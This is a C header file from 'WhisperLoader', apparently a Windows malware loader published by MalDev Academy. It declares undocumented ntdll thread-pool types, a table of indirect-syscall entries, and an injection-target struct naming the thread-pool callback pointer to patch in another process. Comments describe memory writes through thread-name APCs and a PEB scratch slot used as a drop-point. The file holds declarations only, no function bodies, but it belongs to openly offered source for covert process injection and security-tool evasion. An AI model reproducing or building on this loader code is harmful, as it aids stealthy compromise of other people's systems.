// Copyright 2026 MalDev Academy
// WhisperLoader - Licensed under the Apache License, Version 2.0 (the "License")
// https://github.com/Maldev-Academy/WhisperLoader

#pragma once
#ifndef HEADERS_H
#define HEADERS_H


#include <windows.h>
#include <intrin.h>
#include <immintrin.h>
#include <string.h>
#include <wchar.h>

#include "Structures.h"
#include "DbgMacros.h"               
#include "InternalStructures.h"      
#include "IndirectSyscalling.h"     
#include "ResolveAPIs.h"       
#include "ReadThroughGadgets.h"
#include "WlCrypto.h"
#include "WlRules.h"
#include "Generated.h"       // per-build hashes, key material, rules and switches (written by whispergen.py)

// MSVC and mingw spell alignment differently
#if defined(_MSC_VER)
#define WL_ALIGN(n)                   __declspec(align(n))
#else
#define WL_ALIGN(n)                   __attribute__((aligned(n)))
#endif

// =================================================================================================================
// The following constants are used only in WriteMemoryViaThreadNameApc
// Read the comments in WriteMemoryViaThreadNameApc for more info

#define MAX_THREAD_NAME_LEN         0xFFFE                                          // Kernel cap for ThreadNameInformation: 64KB - sizeof(WCHAR)
// TNC_WAIT_TIMEOUT_MS (--timeout) and SPAWN_HARDENED_CHILDREN (--no-harden) are baked by whispergen.py into Generated.h
#define WL_CHUNK_MIN                1024                                            // Smallest TNC chunk when WL_CHUNK_RANDOM is on


/* OPTION 1 */
#define PEB_SCRATCH_SLOT_OFFSET   offsetof(PEB, SpareUlongs)                      // Offset of the PEB scratch slot used as the APC drop-point for the heap pointer (explained below)
C_ASSERT(sizeof(((PEB*)0)->SpareUlongs) >= sizeof(PVOID));                        // Must be at least pointer-sized


/* OPTION 2 */
//#define PEB_SCRATCH_SLOT_OFFSET    offsetof(PEB, PostProcessInitRoutine)           
//C_ASSERT(sizeof(((PEB*)0)->PostProcessInitRoutine) >= sizeof(PVOID));


/* OPTION 3 */
//#define TEB_SCRATCH_SLOT_IDX        63                                              // TlsSlots[63]; last of the 64, but almost always unused. 
//#define TEB_SCRATCH_SLOT_OFFSET     (offsetof(TEB, TlsSlots) + (TEB_SCRATCH_SLOT_IDX * sizeof(PVOID)))
//C_ASSERT(TEB_SCRATCH_SLOT_IDX < RTL_NUMBER_OF(((PTEB)0)->TlsSlots));                // Slot index must be inside the fixed TlsSlots array


#if !defined(PEB_SCRATCH_SLOT_OFFSET) && !defined(TEB_SCRATCH_SLOT_OFFSET)
#error "No scratch slot defined; enable one of OPTION 1, 2, or 3"
#endif
#if defined(PEB_SCRATCH_SLOT_OFFSET) && defined(TEB_SCRATCH_SLOT_OFFSET)
#error "Both PEB and TEB scratch slots defined; enable only one"
#endif

// =================================================================================================================

// Safety cap for the PoolObjectList walk.
#define POOL_OBJECT_LIST_MAX_ITER                   512

// =================================================================================================================

#ifndef PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
#define PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON     (0x00000001ULL << 44)
#endif
#ifndef PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_REMOTE_ALWAYS_ON
#define PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_REMOTE_ALWAYS_ON             (0x00000001ULL << 52)
#endif
#ifndef PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_LOW_LABEL_ALWAYS_ON
#define PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_LOW_LABEL_ALWAYS_ON          (0x00000001ULL << 56)
#endif
#ifndef PROCESS_CREATION_MITIGATION_POLICY_EXTENSION_POINT_DISABLE_ALWAYS_ON
#define PROCESS_CREATION_MITIGATION_POLICY_EXTENSION_POINT_DISABLE_ALWAYS_ON          (0x00000001ULL << 32)
#endif

#define MITIGATION_POLICY_HARDENED                                                                                    \
    ((UINT64)PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON  |                             \
     (UINT64)PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_REMOTE_ALWAYS_ON          |                             \
     (UINT64)PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_LOW_LABEL_ALWAYS_ON       |                             \
     (UINT64)PROCESS_CREATION_MITIGATION_POLICY_EXTENSION_POINT_DISABLE_ALWAYS_ON)

// Mitigation policy applied to the Writer/Flipper children. The rundll32.exe children of a DLL build have to
// load the (unsigned) DLL, so BLOCK_NON_MICROSOFT_BINARIES is dropped for them.
#if WL_IS_DLL
#define WL_CHILD_MITIGATION                                                                                           \
    ((UINT64)PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_REMOTE_ALWAYS_ON          |                             \
     (UINT64)PROCESS_CREATION_MITIGATION_POLICY_IMAGE_LOAD_NO_LOW_LABEL_ALWAYS_ON       |                             \
     (UINT64)PROCESS_CREATION_MITIGATION_POLICY_EXTENSION_POINT_DISABLE_ALWAYS_ON)
#else
#define WL_CHILD_MITIGATION                            MITIGATION_POLICY_HARDENED
#endif


typedef NTSTATUS (NTAPI *fnRtlCreateProcessParametersEx)(
    OUT PRTL_USER_PROCESS_PARAMETERS   *pProcessParameters,
    IN  PUNICODE_STRING                 ImagePathName,
    IN  PUNICODE_STRING                 DllPath                 OPTIONAL,
    IN  PUNICODE_STRING                 CurrentDirectory        OPTIONAL,
    IN  PUNICODE_STRING                 CommandLine             OPTIONAL,
    IN  PVOID                           Environment             OPTIONAL,
    IN  PUNICODE_STRING                 WindowTitle             OPTIONAL,
    IN  PUNICODE_STRING                 DesktopInfo             OPTIONAL,
    IN  PUNICODE_STRING                 ShellInfo               OPTIONAL,
    IN  PUNICODE_STRING                 RuntimeData             OPTIONAL,
    IN  ULONG                           Flags
);

typedef NTSTATUS (NTAPI *fnRtlDestroyProcessParameters)(
    IN PRTL_USER_PROCESS_PARAMETERS     pProcessParameters
);

// =================================================================================================================

typedef VOID (NTAPI *PTP_ALPC_CALLBACK)(
    PTP_CALLBACK_INSTANCE       Instance,
    PVOID                       Context,
    PVOID                       Alpc
);

typedef NTSTATUS (NTAPI *fnTpAllocAlpcCompletion)(
    TP_ALPC**                   OutAlpc,
    HANDLE                      hAlpcPort,
    PTP_ALPC_CALLBACK           Callback,
    PVOID                       Context,
    PTP_CALLBACK_ENVIRON        CallbackEnviron
);

typedef VOID (NTAPI *PTP_JOB_CALLBACK)(
    PTP_CALLBACK_INSTANCE       Instance,
    PVOID                       Context,
    HANDLE                      Job,
    ULONG                       JobNotification,
    ULONG_PTR                   Data
);

typedef NTSTATUS (NTAPI *fnTpAllocJobNotification)(
    TP_JOB**                    OutJob,
    HANDLE                      hJob,
    PTP_JOB_CALLBACK            Callback,
    PVOID                       Context,
    PTP_CALLBACK_ENVIRON        CallbackEnviron
);

typedef NTSTATUS (NTAPI *fnTpAllocIoCompletion)(
    OUT PTP_IO                 *OutIo,
    IN  HANDLE                  hFile,
    IN  PTP_WIN32_IO_CALLBACK   Callback,
    IN  PVOID                   Context OPTIONAL,
    IN  PTP_CALLBACK_ENVIRON    CallbackEnviron OPTIONAL
);

typedef VOID (NTAPI *fnTpReleaseIoCompletion)(
    IN OUT TP_IO*                   Io
);

typedef VOID (NTAPI *fnTpReleaseAlpcCompletion)(
    IN OUT TP_ALPC*                 Alpc
);

typedef VOID (NTAPI *fnTpReleaseJobNotification)(
    IN OUT TP_JOB*                  Job
);


DWORD GetTppIopCleanupGroupMemberVFuncsRva   (IN HMODULE hNtdllModule);
DWORD GetTppAlpcpCleanupGroupMemberVFuncsRva (IN HMODULE hNtdllModule);
DWORD GetTppJobpCleanupGroupMemberVFuncsRva  (IN HMODULE hNtdllModule);

// =================================================================================================================


typedef struct _API_IMPORTS
{
    // kernel32
    PVOID                              pGetThreadDescription;

    // ntdll - Rtl helpers
    PVOID                              pRtlFillMemory;
    PVOID                              pRtlMoveMemory;
    PVOID                              pRtlFreeHeap;
    fnRtlCreateProcessParametersEx     pRtlCreateProcessParametersEx;
    fnRtlDestroyProcessParameters      pRtlDestroyProcessParameters;

    // ntdll - Nt (Called Via APCs) 
    PVOID                              pNtSetEvent;
    PVOID                              pNtClose;

    // ntdll - Tp non-syscall exports
    fnTpAllocAlpcCompletion            pTpAllocAlpcCompletion;
    fnTpAllocJobNotification           pTpAllocJobNotification;
    fnTpAllocIoCompletion              pTpAllocIoCompletion;
    fnTpReleaseIoCompletion            pTpReleaseIoCompletion;
    fnTpReleaseAlpcCompletion          pTpReleaseAlpcCompletion;
    fnTpReleaseJobNotification         pTpReleaseJobNotification;

    // ntdll - internal data tables (base + RVA, not exports)
    PVOID                              pTppIopCleanupGroupMemberVFuncs;
    PVOID                              pTppAlpcpCleanupGroupMemberVFuncs;
    PVOID                              pTppJobpCleanupGroupMemberVFuncs;

} API_IMPORTS, *PAPI_IMPORTS;

typedef struct _NT_SYSCALLS
{
    NT_SYSCALL  ntOpenProcess;
    NT_SYSCALL  ntQuerySystemInformation;
    NT_SYSCALL  ntOpenThread;
    NT_SYSCALL  ntQueryInformationProcess;
    NT_SYSCALL  ntClose;
    NT_SYSCALL  ntQueryVirtualMemory;
    NT_SYSCALL  ntAllocateVirtualMemory;
    NT_SYSCALL  ntFreeVirtualMemory;
    NT_SYSCALL  ntQueueApcThread;
    NT_SYSCALL  ntProtectVirtualMemory;
    NT_SYSCALL  ntCreateUserProcess;
    NT_SYSCALL  ntAlertThread;
    NT_SYSCALL  ntSetInformationThread;
    NT_SYSCALL  ntReadVirtualMemory;
    NT_SYSCALL  ntCreateEvent;
    NT_SYSCALL  ntDuplicateObject;
    NT_SYSCALL  ntWaitForSingleObject;
    NT_SYSCALL  ntSetIoCompletion;
    NT_SYSCALL  ntQueryInformationWorkerFactory;
    NT_SYSCALL  ntQueryInformationThread;
    NT_SYSCALL  ntDelayExecution;
    NT_SYSCALL  ntGetContextThread;
    NT_SYSCALL  ntOpenFile;
    NT_SYSCALL  ntQueryVolumeInformationFile;
    NT_SYSCALL  ntOpenSymbolicLinkObject;
    NT_SYSCALL  ntQuerySymbolicLinkObject;
    NT_SYSCALL  ntCreateIoCompletion;
    NT_SYSCALL  ntCreateWorkerFactory;
    NT_SYSCALL  ntOpenProcessToken;
    NT_SYSCALL  ntQueryInformationToken;

    NT_SYSCALL  ntCreateNamedPipeFile;
    NT_SYSCALL  ntCreateJobObject;
    NT_SYSCALL  ntAlpcCreatePort;

} NT_SYSCALLS, *PNT_SYSCALLS;


typedef struct _TP_INJECT_TARGET
{
    // Target Process / Thread Context 
    DWORD           dwProcessId;
    DWORD           dwThreadId;
    HANDLE          hProcess;
    HANDLE          hThread;
    HANDLE          hIoCompletion;
    WCHAR           wszProcessName[MAX_PATH];

    // Pool Object Found In Target 
    TP_OBJECT_KIND  TpObjectFound;           // Type found: TP_IO or TP_ALPC or TP_JOB
    PVOID           pOuterBase;              // Base VA of containing TP_IO / TP_ALPC / TP_JOB
    PVOID           pTpDirectVA;             // VA of &TP_<kind>.Direct  (KeyContext for NtSetIoCompletion)
    PVOID           pTpDirectCallbackVA;     // VA of &TP_DIRECT.Callback (8-byte patch target)
    PVOID           pOriginalCallback;       // Current Callback value   (seeded into restore stub)

} TP_INJECT_TARGET, *PTP_INJECT_TARGET;



// =================================================================================================================

extern API_IMPORTS          g_WinAPIs;
extern NT_SYSCALLS          g_Syscalls;
extern TP_INJECT_TARGET     g_tpInjectTarget;

// =================================================================================================================

#endif // !HEADERS_H
